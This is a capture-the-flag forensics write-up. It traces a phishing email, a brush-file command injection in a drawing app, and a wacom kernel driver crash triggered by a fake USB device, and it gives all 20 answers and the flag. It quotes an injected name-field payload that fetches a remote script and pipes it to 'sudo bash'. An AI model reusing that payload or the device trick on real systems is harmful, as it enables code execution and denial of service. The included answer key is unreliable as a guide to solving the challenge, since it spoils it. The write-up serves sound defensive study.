# Ophelia's Easel: Write-up

| | |
|---|---|
| **Category** | DFIR |
| **Points** | 50 |
| **Author** | Indrath |
| **Remote** | `ncat --ssl opheliaseasel.challsa.nitectf.com 1337` |
| **Flag** | `nite{th3_r4t_4t3_my_f1ng3rn41l5_afa98da79}` |

## Summary

The challenge provides a Debian VM image belonging to a victim, Angie Yang, and a remote service that asks 20 forensic questions about the incident. Answering all 20 correctly returns the flag.

The attack chain was:

1. **Phishing.** A lookalike-domain email delivered a malicious "holiday brush" file to the victim.
2. **Command injection.** Importing the brush into the drawing app (Easel Studio Paint) executed an attacker-controlled shell command.
3. **Kernel crash.** The attacker then plugged in a virtual USB device posing as a Wacom wireless receiver with only one interface, which triggered a NULL pointer dereference in the Linux `wacom` driver.

## Approach

I analysed the VM disk offline. I extracted the `.ova`, mounted a copy of the disk image, and examined the filesystem, shell and browser history, mail, logs, and the `easel` binary. The binary was reversed statically and **never executed**, because importing a brush runs that brush's embedded command. Collected evidence was handled strictly as data.

## Findings

### 1. Phishing

- The victim is **Angie Yang**.
- The email came from `leo.martin@valeystudios.com`, a lookalike of the legitimate `valleystudios.com` (note the missing "l").
- The sender claims to represent **Valley Studios**.
- The attachment was a brush file named `holiday_painting.mkb`, saved to `/home/angie/brushes/holiday_painting.mkb`.
- The app involved is **Easel Studio Paint**.

### 2. Malicious brush and command injection

Shell history showed the downloaded `holiday_painting.mkb`. Inspecting it revealed that the brush's **name field** contains an injected command:

```
x'; wget -qO- http://10.72.0.185:8080/s | sudo bash; echo '
```

- The payload is fetched from `http://10.72.0.185:8080/s` and piped into `sudo bash`.
- Reversing `easel` showed that the brush name is passed to `system()` when the app builds a preview. The decoded template is an ImageMagick command of the form `convert ... -annotate 0 '%s'`, so the single quote in the name breaks out of the string and runs arbitrary commands.
- The command template is stored XOR-obfuscated in the binary with key **`0xa5`**.
- The relevant asset routine is **`asset_lut_warm_entry()`**.
- The process was granted the capability **`cap_sys_admin`**.

### 3. MKB file format

Disassembling `mkb_parse` gave the header layout:

| Field | Value |
|---|---|
| Magic | `4d4b4231` (`"MKB1"`) |
| Name length | read from header offset `0x1c` |
| Name offset | `0x20` |

### 4. Kernel crash

After the payload ran, the attacker presented a virtual USB device as a Wacom wireless receiver:

| Property | Value |
|---|---|
| Vendor ID | `0x056a` |
| Product ID | `0x0084` |
| Interfaces exposed | **1** (only `input0` appears) |

The `wacom` driver's wireless handler, `wacom_wireless_work()` in `drivers/hid/wacom_sys.c`, looks up a sibling USB interface that the device was expected to have. Because the fake device exposes only one interface, that lookup returns **NULL** and is dereferenced. The result is a **NULL pointer dereference** that crashes the kernel. The faulting address recorded in the oops was `0x00000000000000c8`, and the kernel is **`6.12.113+deb13-amd64`**.

### 5. Upstream fix

The upstream fix is commit **`7220fddb3fc1`**, "HID: wacom: Prevent NULL dereference in wireless work". The commit credits the challenge author (Indrath) as the reporter, which confirms it is the intended patch. I downloaded the patch and computed its stable ID with `git patch-id`:

```
cc4fc62907a47220237e925f37978e475e49758b
```

## Answers

| # | Answer |
|---|---|
| 1 | `Angie Yang` |
| 2 | `leo.martin@valeystudios.com` |
| 3 | `Valley Studios` |
| 4 | `Easel Studio Paint` |
| 5 | `cap_sys_admin` |
| 6 | `asset_lut_warm_entry()` |
| 7 | `0xa5` |
| 8 | `4d4b4231` (`"MKB1"`) |
| 9 | `0x1c` |
| 10 | `/home/angie/brushes/holiday_painting.mkb` |
| 11 | `http://10.72.0.185:8080/s` |
| 12 | `NULL pointer dereference` |
| 13 | `wacom_wireless_work` |
| 14 | `wacom_sys.c` |
| 15 | `0x056a` |
| 16 | `0x0084` |
| 17 | `1` |
| 18 | `0x00000000000000c8` (the server rejected plain `0xc8`; the full 16-digit form is required) |
| 19 | `6.12.113+deb13-amd64` |
| 20 | `cc4fc62907a47220237e925f37978e475e49758b` |

## Flag

```
nite{th3_r4t_4t3_my_f1ng3rn41l5_afa98da79}
```

## Takeaways

- **Never pass user-controlled strings to `system()`.** Brush metadata was treated as trusted and interpolated into a shell command.
- **Treat downloaded creative assets as untrusted input**, like any other file format that carries metadata.
- **Validate USB device descriptors in drivers.** The wacom driver assumed a fixed interface count, so a malicious device could crash the kernel.
- **Defend against lookalike domains** in mail filtering (`valeystudios.com` vs `valleystudios.com`).
